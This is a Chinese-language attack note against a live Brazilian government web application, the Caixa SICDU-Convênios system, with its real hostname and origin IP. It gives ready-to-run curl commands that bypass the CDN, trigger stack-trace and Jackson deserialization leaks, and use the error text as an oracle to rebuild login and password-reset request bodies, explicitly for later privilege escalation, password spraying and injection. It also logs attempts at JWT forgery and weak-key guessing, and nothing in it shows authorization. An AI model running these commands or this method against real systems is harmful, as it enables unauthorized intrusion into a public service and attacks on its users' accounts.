# SICDU-Convênios 匿名错误页信息泄露（JBoss EAP/RESTEasy + Jackson）

## 0. 前置条件
- 目标：`https://cadastrodeusuario.caixa.gov.br/sicdu-convenios-web/rest/*`（源站 179.191.178.65，前有 Azion 边缘，实测不回挑战：`shieldsquare-response: 0`）。
- 不需要账号、Cookie、Token。
- 必须带自定义头 `SIGLA_SISTEMA: SICDU`（前端 `HTTPInterceptor.js` 硬编码的公开常量；缺失时门禁先返回鉴权失败，到不了异常页）。
- 本机挂系统代理 / Clash fake-ip 时必须 `--noproxy '*'`，并建议 `--resolve` 钉源站，否则会拿到代理页造成假 500/假 400。

通用变量：
```bash
H=cadastrodeusuario.caixa.gov.br
IP=179.191.178.65
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36'
```

## 1. 形态 A：JWT 解析异常穿透到 JBoss 错误页（泄露 Java 堆栈 + 内部类/方法/行号）

```bash
curl -sS -k --noproxy '*' --resolve $H:443:$IP -A "$UA" -i \
  -H 'SIGLA_SISTEMA: SICDU' \
  -H 'Authorization: Bearer aaa' \
  -H 'Content-Type: application/json' \
  -X POST --data '{}' \
  "https://$H/sicdu-convenios-web/rest/conveniado/usuario/consultar"
```

实测回显：`HTTP/2 500`，`content-type: text/html;charset=utf-8`，1976 字节，标题与正文：

```
JBWEB000065: HTTP Status 500 - JWT strings must contain exactly 2 period characters. Found: 0
io.jsonwebtoken.MalformedJwtException: JWT strings must contain exactly 2 period characters. Found: 0
	io.jsonwebtoken.impl.DefaultJwtParser.parse(DefaultJwtParser.java:223)
	io.jsonwebtoken.impl.DefaultJwtParser.parse(DefaultJwtParser.java:458)
	io.jsonwebtoken.impl.DefaultJwtParser.parseClaimsJws(DefaultJwtParser.java:518)
	br.gov.caixa.sicdu.core.web.JWTUtil.validate(JWTUtil.java:62)
	br.gov.caixa.sicdu.core.web.filtro.SecurityFilter.validaToken(SecurityFilter.java:106)
	br.gov.caixa.sicdu.core.web.filtro.SecurityFilter.doFilter(SecurityFilter.java:79)
	br.gov.caixa.sicdu.conveniado.web.rest.seguranca.filtro.SicduConveniadoSecurityFilter.doFilter(SicduConveniadoSecurityFilter.java:41)
```

判据：200/401/403 之外出现 `JBWEB000065: HTTP Status 500` + `JBWEB000070: exception` 段落 + 应用自身包名（`br.gov.caixa...`）即为命中。

附带信息：
- 过滤器链顺序与两个过滤器职责：`SicduConveniadoSecurityFilter`（41 行调用）→ `SecurityFilter.doFilter(79)` → `validaToken(106)` → `JWTUtil.validate(62)`。
- JWT 库为 `io.jsonwebtoken`(jjwt) 1.x，解析入口 `DefaultJwtParser.parseClaimsJws`。
- 白色盲打 `Authorization: Bearer <alg=none 令牌>` 同样 500，但异常为 `io.jsonwebtoken.UnsupportedJwtException: Unsigned Claims JWTs are not supported.` —— 说明服务端显式拒绝无签名令牌。

## 2. 形态 B：Jackson 反序列化报错直接点名 DTO / 实体类（字段 oracle）

### B1 登录接口
```bash
curl -sS -k --noproxy '*' --resolve $H:443:$IP -A "$UA" -i \
  -H 'SIGLA_SISTEMA: SICDU' -H 'Content-Type: application/json' \
  -X POST --data '{"login":"x"}' \
  "https://$H/sicdu-convenios-web/rest/seguranca/login"
```
实测：`HTTP/2 400`，2327 字节

```
JBWEB000065: HTTP Status 400 - org.codehaus.jackson.map.exc.UnrecognizedPropertyException:
Unrecognized field "login"
(Class br.gov.caixa.sicdu.conveniado.web.rest.seguranca.SegurancaConveniadoRest$Login),
not marked as ignorable
 at [Source: org.jboss.resteasy.core.interception.MessageBodyReaderContextImpl$InputStreamWrapper@...; line: 1, column: 11]
 (through reference chain: br.gov.caixa.sicdu.conveniado.web.rest.seguranca.Login["login"])
```

### B2 找回口令接口
```bash
curl -sS -k --noproxy '*' --resolve $H:443:$IP -A "$UA" -i \
  -H 'SIGLA_SISTEMA: SICDU' -H 'Content-Type: application/json' \
  -X POST --data '{"cpf":"00000000191","email":"x"}' \
  "https://$H/sicdu-convenios-web/rest/seguranca/esquecisenha"
```
实测：`HTTP/2 400`，2159 字节

```
Unrecognized field "email" (Class br.gov.caixa.sicdu.core.entity.Usuario), not marked as ignorable
 (through reference chain: br.gov.caixa.sicdu.core.entity.Usuario["email"])
```

判据：400 + `org.codehaus.jackson.map.exc.UnrecognizedPropertyException`，正文里的 `(Class <全限定类名>)` 就是该端点请求体绑定的 DTO / JPA 实体。

## 3. 怎么用（字段名 oracle，重建请求模型）
1. 固定端点，URL 与头不变。
2. 正文里一次只放一个新候选字段名，值给合法标量，例如 `{"<candidate>":"x"}`。
3. 读判据：
   - 回 `Unrecognized field "<candidate>"` → 该字段**不属于**这个 DTO，换下一个。
   - 不再报 Unrecognized，而转为业务错误（如 MA066 必填、MNERRO031 口令规范、MN053 等）→ 字段名**命中**，且从报错分支还能推断校验顺序。
4. 逐个把名字凑齐（可从 SPA bundle 的 TypeScript/JS 模型、`constant.js`、source map 取候选词，比盲猜快得多），即可构造登录/找回的完整合法请求体，供后续越权、口令喷射或注入测试使用。
5. 同类实体（`core.entity.Usuario`）被多个端点复用，一个端点拿到的字段集通常可平移到该系统的其它 `rest/*` 端点。

## 4. 泄露价值与定级
- 内部包名/类名/行号 → 精准定位 `SecurityFilter`/`JWTUtil` 实现，配合前端 bundle 可推断鉴权分支与令牌 claim 结构；为白盒或后续利用提供精确落点（例：`JWTUtil.java:62` 就是验签调用点）。
- DTO/实体全名 → 直接给出持久层实体（`core.entity.Usuario`）与 Web 层 DTO（`SegurancaConveniadoRest$Login`），可用于字段枚举与构造写面。
- 未直接导致鉴权绕过或数据读取，按信息泄露中危登记。

## 5. 阴性边界（同一面已证否，别再重复投入）
- JWT HS256 验签正常：篡改 payload 后一律被拒。
- `alg=none` 空签名被显式拒绝（`UnsupportedJwtException: Unsigned Claims JWTs are not supported.`）。
- `%2e%2e`/多重斜杠等路径归一化绕过无效（所有路径仍落到同一过滤器）。
- 常见弱签名密钥（secret/password/caixa/sicdu 等字典）均验不过。
- 结论：此系统适合作为「信息泄露 + 请求模型还原」的取数面，不适合继续尝试 JWT 伪造拿权限。

## 6. 常见失败原因
| 现象 | 原因 |
|---|---|
| 401/403 无堆栈 | 漏了 `SIGLA_SISTEMA: SICDU`，请求在门禁层被挡，未进业务代码 |
| 收到 Azion 默认错误页 / 502 / 假 200 | 走了系统代理或 CDN 中间盒；改 `--noproxy '*'` + `--resolve` 直连源站 |
| 400 但无异常类名 | `Content-Type` 不是 `application/json`，或正文本身是合法 JSON 却没给未知字段 |
| 404 | 路径前缀写错：必须 `/sicdu-convenios-web/rest/...`（应用上下文不可省） |
| 500 但无堆栈（仅通用页） | 目标侧已关闭异常回显 / 加了统一错误页 → 该面失效，转其它信息面 |